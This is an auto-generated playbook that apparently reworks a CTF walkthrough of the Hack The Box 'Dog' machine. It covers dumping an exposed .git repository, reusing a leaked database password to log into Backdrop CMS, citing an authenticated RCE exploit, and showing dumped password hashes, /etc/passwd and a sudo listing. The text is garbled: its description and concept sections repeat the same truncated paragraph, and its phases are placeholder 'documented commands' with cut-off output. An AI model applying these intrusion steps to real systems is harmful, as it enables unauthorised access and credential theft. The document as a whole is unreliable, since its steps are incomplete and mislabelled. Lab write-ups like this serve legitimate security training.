# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BE5C682ACE0A4FD0`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Dog/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Dog/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon Page check And from the nmap scan, we can get the .git From the settings.php, I found a interesting credit here. $database = 'mysql://root:BackDropJ2024DS2024@127.0.0.1/backdrop'; We have get one of the valid password, so we want to try to get the valid username In this place, BackDropScan would be a good choice here, or we can also use burpsuite to check them. https://github.com/FisMatHack/BackDropScan.git Then we successfully get the valid username tiffany@dog.htb And we can also use tiffany@dog.htb:BackDropJ2024DS2024 to login to the dashboard. Let's enumerate the version of this CMS I found that from http://{target_ip}/?q=admin/reports/status Then by searching from exploit-db, we found Backdrop CMS 1.27.1 - Authenticated Remote Command Execution (RCE) Run this exploit script, we can get a directory shell, we need to compress it into a .tar.gz Install it via http://dog.htb/?q

## Concept

1, Recon Page check And from the nmap scan, we can get the .git From the settings.php, I found a interesting credit here. $database = 'mysql://root:BackDropJ2024DS2024@127.0.0.1/backdrop'; We have get one of the valid password, so we want to try to get the valid username In this place, BackDropScan would be a good choice here, or we can also use burpsuite to check them. https://github.com/FisMatHack/BackDropScan.git Then we successfully get the valid username tiffany@dog.htb And we can also use tiffany@dog.htb:BackDropJ2024DS2024 to login to the dashboard. Let's enumerate the version of this CMS I found that from http://{target_ip}/?q=admin/reports/status Then by searching from exploit-db, we found Backdrop CMS 1.27.1 - Authenticated Remote Command Execution (RCE) Run this exploit script, we can get a directory shell, we need to compress it into a .tar.gz Install it via http://dog.htb/?q

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, burpsuite, netcat, file, tcpdump, john, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 97:2a:d2:2c:89:8a:d3:ed:4d:ac:00:d2:1e:87:49:a7 (RSA)
|   256 27:7c:3c:eb:0f:26:e9:62:59:0f:0f:b1:38:c9:ae:2b (ECDSA)
|_  256 93:88:47:4c:69:af:72:16:09:4c:ba:77:1e:3b:3b:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-robots.txt: 22 disallowed entries (15 shown)
| /core/ /profiles/ /README.md /web.config /admin 
| /comment/reply /filter/tips /node/add /search /user/register 
|_/user/password /user/login /user/logout /?q=admin /?q=comment/reply
|_http-title: Home | Dog
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-generator: Backdrop CMS 1 (https://backdropcms.org)
| http-git: 
|   {target_ip}:80/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|_    Last commit message: todo: customize url aliases.  reference:https://docs.backdro...
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
#
# robots.txt
#
# This file is to prevent the crawling and indexing of certain parts
# of your site by web crawlers and spiders run by sites like Yahoo!
# and Google. By telling these "robots" where not to go on your site,
# you save bandwidth and server resources.
#
# This file will be ignored unless it is at the root of your host:
# Used:    http://example.com/robots.txt
# Ignored: http://example.com/site/robots.txt
#
# For more information about the robots.txt standard, see:
# http://www.robotstxt.org/robotstxt.html
#
# For syntax checking, see:
# http://www.robotstxt.org/checker.html

User-agent: *
Crawl-delay: 10
# Directories
Disallow: /core/
Disallow: /profiles/
# Files
Disallow: /README.md
Disallow: /web.config
# Paths (clean URLs)
Disallow: /admin
Disallow: /comment/reply
Disallow: /filter/tips
Disallow: /node/add
Disallow: /search
Disallow: /user/register
Disallow: /user/password
Disallow: /user/login
Disallow: /user/logout
# Paths (no clean URLs)
Disallow: /?q=admin
Disallow: /?q=comment/reply
Disallow: /?q=filter/tips
Disallow: /?q=node/add
Disallow: /?q=search
Disallow: /?q=user/password
Disallow: /?q=user/register
Disallow: /?q=user/login
Disallow: /?q=user/logout

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
git-dumper http://{target_ip}:80/.git/ ./git-repo-dump

drwxrwxr-x 8 wither wither  4096 Mar  9 19:00 .
drwxrwxr-x 4 wither wither  4096 Mar  9 19:00 ..
drwxrwxr-x 7 wither wither  4096 Mar  9 19:00 .git
-rwxrwxr-x 1 wither wither 18092 Mar  9 19:00 LICENSE.txt
-rwxrwxr-x 1 wither wither  5285 Mar  9 19:00 README.md
drwxrwxr-x 9 wither wither  4096 Mar  9 19:00 core
drwxrwxr-x 7 wither wither  4096 Mar  9 19:00 files
-rwxrwxr-x 1 wither wither   578 Mar  9 19:00 index.php
drwxrwxr-x 2 wither wither  4096 Mar  9 19:00 layouts
-rwxrwxr-x 1 wither wither  1198 Mar  9 19:00 robots.txt
-rwxrwxr-x 1 wither wither 21732 Mar  9 19:00 settings.php
drwxrwxr-x 2 wither wither  4096 Mar  9 19:00 sites
drwxrwxr-x 2 wither wither  4096 Mar  9 19:00 themes
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
-------+------------+--------+----------+----------+---------+----------------------------+------------+
| uid | name              | pass                                                    | mail                       | signature | signature_format | created    | changed    | access     | login      | status | timezone | language | picture | init                       | data       |
+-----+-------------------+---------------------------------------------------------+----------------------------+-----------+------------------+------------+------------+------------+------------+--------+----------+----------+---------+----------------------------+------------+
|   0 |                   |                                                         |                            |           | NULL             |          0 |          0 |          0 |          0 |      0 | NULL     |          |       0 |                            | NULL       |
|   1 | jPAdminB          | $S$E7dig1GTaGJnzgAXAtOoPuaTjJ05fo8fH9USc6vO87T./ffdEr/. | jPAdminB@dog.htb           |           | NULL             | 1720548614 | 1720584122 | 1720714603 | 1720584166 |      1 | UTC      |          |       0 | jPAdminB@dog.

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
Matching Defaults entries for johncusack on dog:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User johncusack may run the following commands on dog:
    (ALL : ALL) /usr/local/bin/bee

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Dog/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Dog/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
